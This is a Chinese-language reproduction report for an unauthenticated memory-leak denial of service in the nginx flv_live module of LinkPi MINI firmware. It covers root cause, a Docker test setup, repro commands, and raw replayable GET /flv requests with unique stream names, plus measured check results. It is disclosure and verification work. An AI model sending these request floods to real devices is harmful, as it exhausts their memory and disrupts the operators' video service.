# VULN-flvlive-stream-leak-dos —— LinkPi MINI 20260930 nginx `flv_live` 未认证远程内存泄漏（每条唯一 `stream=` 请求泄漏一个 `ngx_rtmp_live_stream_t`，只增不减，最终 OOM DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi MINI（HiSilicon HI3516CV610，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`）
- 组件：nginx 1.22.1 + nginx-http-flv-module 1.2.4，`location /flv`（`flv_live on`）+ rtmp `application live`
- 根因：
  - `flv_live` 对每个新的 `stream=` 名向 rtmp 的 `lacf->streams[]` 插入 `ngx_rtmp_live_stream_t` 节点，但连接关闭后不回收（无删除路径）。
  - 未认证请求即可触发；名字唯一则条目线性增长，内存只增不减。
- 触发：大量未认证 `GET /flv?port=1935&app=live&stream=<唯一名>` 请求（带 Host 头，HTTP/1.1）；每条唯一 stream 使 `/stat` 的 `<stream>` 计数 +1 且连接关闭后不回退。
- 可观察现象（实测）：
  - 对照：100 次同名 stream 最多产生 1 条（本轮 0→1）；再次 100 次同名仍为 1 条。
  - 泄漏 A：200 个唯一名 → `<stream>` 1 → 201，立即与 0.5s 后均 201；再 200 个 → 401（线性）。
  - worker VmRSS 14492 kB → 14872 kB（+380 kB，400 个唯一名）；nginx 仍可服务（`/dashboard.php` 302）。
- 证据：`evidence/VULN-flvlive-stream-leak-dos.pcap`（6024 帧，sha256 `51862e70e590c5a5324c1e769fc941bfdb1508f15be58e04f00b7bed36d961ed`）、`poc/VULN-flvlive-stream-leak-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 请求必须命中 80 端口 `location /flv`，带 `port=1935`（匹配 `/usr/nginx/conf/rtmp.conf` 的 `listen 1935`）和 `app=live`（已配置的 application）；有 Host 头（无 Host 的 HTTP/1.0 会先触发另一条已交付的空指针崩溃 `VULN-flvlive-null-deref-dos`）。
- 名字必须是「新」的 `stream=` 值才会增长；重复名字复用已有节点。
- 每个请求泄漏量固定（一个 `ngx_rtmp_live_stream_t` 结构体 + pool 块；MINI 实测 400 个唯一名 VmRSS +380 kB ≈ 0.95 kB/请求）。结论是「可持续累积」而非「一次请求即崩溃」：实验台未把内存耗尽，OOM 为由此推出的影响。
- 观察通道在容器内（非公网可观测）：固件 `nginx.conf` 另有 `listen 8888` 的 `location /stat { rtmp_stat all; }`（127.0.0.1，未发布到宿主）；攻击者侧不需要该通道（触发只走 80 端口）。
- MINI（qemu 下较慢）的时序差异（如实记录）：一次并发批次里约 5–10% 的 `/flv` 请求会在 on_play notify（`127.0.0.1/link/rtmpAuth.php`）回包前被客户端断开，因而没有登记 stream 条目。PoC 的 leak A/B 采用「发送唯一名后读 `/stat` 计数，不足则补发新唯一名」循环（`fill_unique()`），本轮实际 200/200、200/200 一次到位。
- 同名 stream 重入时观察到「空闲条目回收」现象（容器内手工实验：已有 3 / 6 / 7 条时发 100 次同名并发请求，计数回落到 1 / 0 / 0）——与 ENC1V3 上同名对照 1→1 的表现一致但更明显。因此 MINI 上泄漏的持续性是「在未被同名重入触发回收前」成立；本轮 leak A/B 的唯一名增长（1→201→401）与 0.5s 后保持 201 均实测成立。未进一步定位该回收路径（不在本轮范围）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-mini-20260930.zip`（61,584,443 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-mini-20260930.zip`，
  Last-Modified 2026-10-10）
  - zip sha256：`9a2dbeab3fc7876ae4b152a8e6fbae49ade0c923e8c6f44f0eb218fe08580c05`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 119611130）sha256：`a1303a4506966d68ee98caaa8a2b6d244b097830b2828f7ff33d0a838adb6d9b`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=286, files=1717, exec=794, links=1557；
    ubireader 在非 root 下提取为 0644）；`var/run/crond.reboot` 原 inode 000，chmod 644 供 docker build 读取。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 20260930 逐字节一致（`diff -rq` 仅 ENC1V3 多一个 `mixer/` 目录）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/link/shell` 与 ENC1V3 一致，仅 `init/chip.sh`（HI3516CV610 初始化）、新增 `uvc.sh` 及厂商残留的 `.swp` 文件不同。
    `/usr/nginx/conf` 与 ENC1V3 逐字节一致。
- **镜像**：`linkpi-mini:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（静态链接，不需要 LD_LIBRARY_PATH）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（stat XML 内 `<nginx_http_flv_version>1.2.4</...>`），
    `X-Powered-By: PHP/7.3.29`（比 ENC1V3 的 PHP 8.0.28 更旧），php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 字节一致 → Web 层条目的根因原样存在；
  3. **BusyBox v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1），`tar` 拒绝 symlink 成员；
  4. **PHP 7.3.29**（ENC1 / ENC1V3 为 8.0.28）且构建**缺 `uniqid()`**——`lph_login` 端点 fatal（500）；
  5. **没有 `/link/bin/Monitor`**（app.sh 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端；
  6. `/etc/group` 里 gid 0 同时被命名为 `audio`（`audio:x:0:audio` 排在 root 之后），BusyBox `id` 显示
     `gid=0(audio) groups=0(audio)`（不是 gid 变了，是名字查找取到了 audio）；
  7. `service.json`：ndi/sls/frp/trans=false（ENC1V3 的 ndi/sls/frp 为 true）；无 PTZ/IT6630/Scriptor/mqtt/sls/gdb；
     新增 `uvc.sh`、`misc/capture.json`、`trans.json`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_mini_20260930 linkpi-mini:20260930
PORT=$(docker port linkpi_mini_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-stream-leak-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-stream-leak-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| # | 请求（共 602 个，全部带 `X-Repro-Nonce`） | 说明 |
|---|---|---|
| — | `GET /flv` | 600 次 |
| — | `GET /dashboard.php` | 2 次 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（nginx 存活）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-3e5503cc495fd84f8f67687b
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=d63b49de5a8f574dda417b3dc59792d2; path=/
Location: /login.php
```

### 第 2 步：对照：100 次同名的 `/flv` 请求（`stream=leakctl_<tag>`）→ `<stream>` 计数只 +1

```http
GET /flv?port=1935&app=live&stream=leakctl_fd23551f HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-3e5503cc495fd84f8f67687b
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

### 第 3 步：触发：200 次唯一 stream 名（`stream=leak_<tag>_a000` …）→ `<stream>` 计数 +200 且不回落；再 200 次 `leak_<tag>_b…` 再 +200

```http
GET /flv?port=1935&app=live&stream=leak_a_fd23551f_0001 HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-3e5503cc495fd84f8f67687b
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应体：`/flv` 进入 `ngx_rtmp_live_play` 后保持长连接，PoC 等 0.08 s 即断开；泄漏发生在服务端 `lacf->pool`（每次唯一 stream 名分配一个 `ngx_rtmp_live_stream_t`）。计数/内存观察走容器内 `127.0.0.1:8888/stat` 与 `/proc/<pid>/status`（见正文与 §5）。

## 5. 判定依据（证据）

- `evidence/VULN-flvlive-stream-leak-dos.pcap`：**6024 帧**；sha256 `51862e70e590c5a5324c1e769fc941bfdb1508f15be58e04f00b7bed36d961ed`
- nonce：`RV-3e5503cc495fd84f8f67687b`（MANIFEST 同名；PCAP 原始字节出现 **602** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57143`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: GET /dashboard.php -> 302 (nginx alive): status_line='HTTP/1.1 302 Found'` |
| PASS | `control: 100 x /flv with one SAME stream name -> <stream> count +<=1: streams 0 -> 1 (expect at most +1)` |
| PASS | `control: 100 x /flv with the SAME name again -> <stream> count +<=1: streams 1 -> 1 (expect at most +1)` |
| PASS | `leak A: /flv with 200 unique stream names -> <stream> count +200: streams 1 -> 201 (expect 201; 200 requests sent)` |
| PASS | `leak A: entries remain after every connection is closed: streams 201 (immediately) -> 201 (0.5s later)` |
| PASS | `leak B: 200 more unique names -> <stream> count +200 again (linear): streams 201 -> 401 (expect 401; 200 requests sent)` |
| PASS | `worker VmRSS grew after 400 unique-name requests (leaked objects): rss 14492 kB -> 14872 kB (delta 380 kB)` |
| PASS | `after leak: GET /dashboard.php -> 302 (nginx still serving): status_line='HTTP/1.1 302 Found'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 在容器内把内存真正耗尽（OOM）。
- `/stat` 之外的观察面。
- 同名重入触发空闲条目回收的代码路径与触发条件（只记录现象）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-flvlive-stream-leak-dos.md`
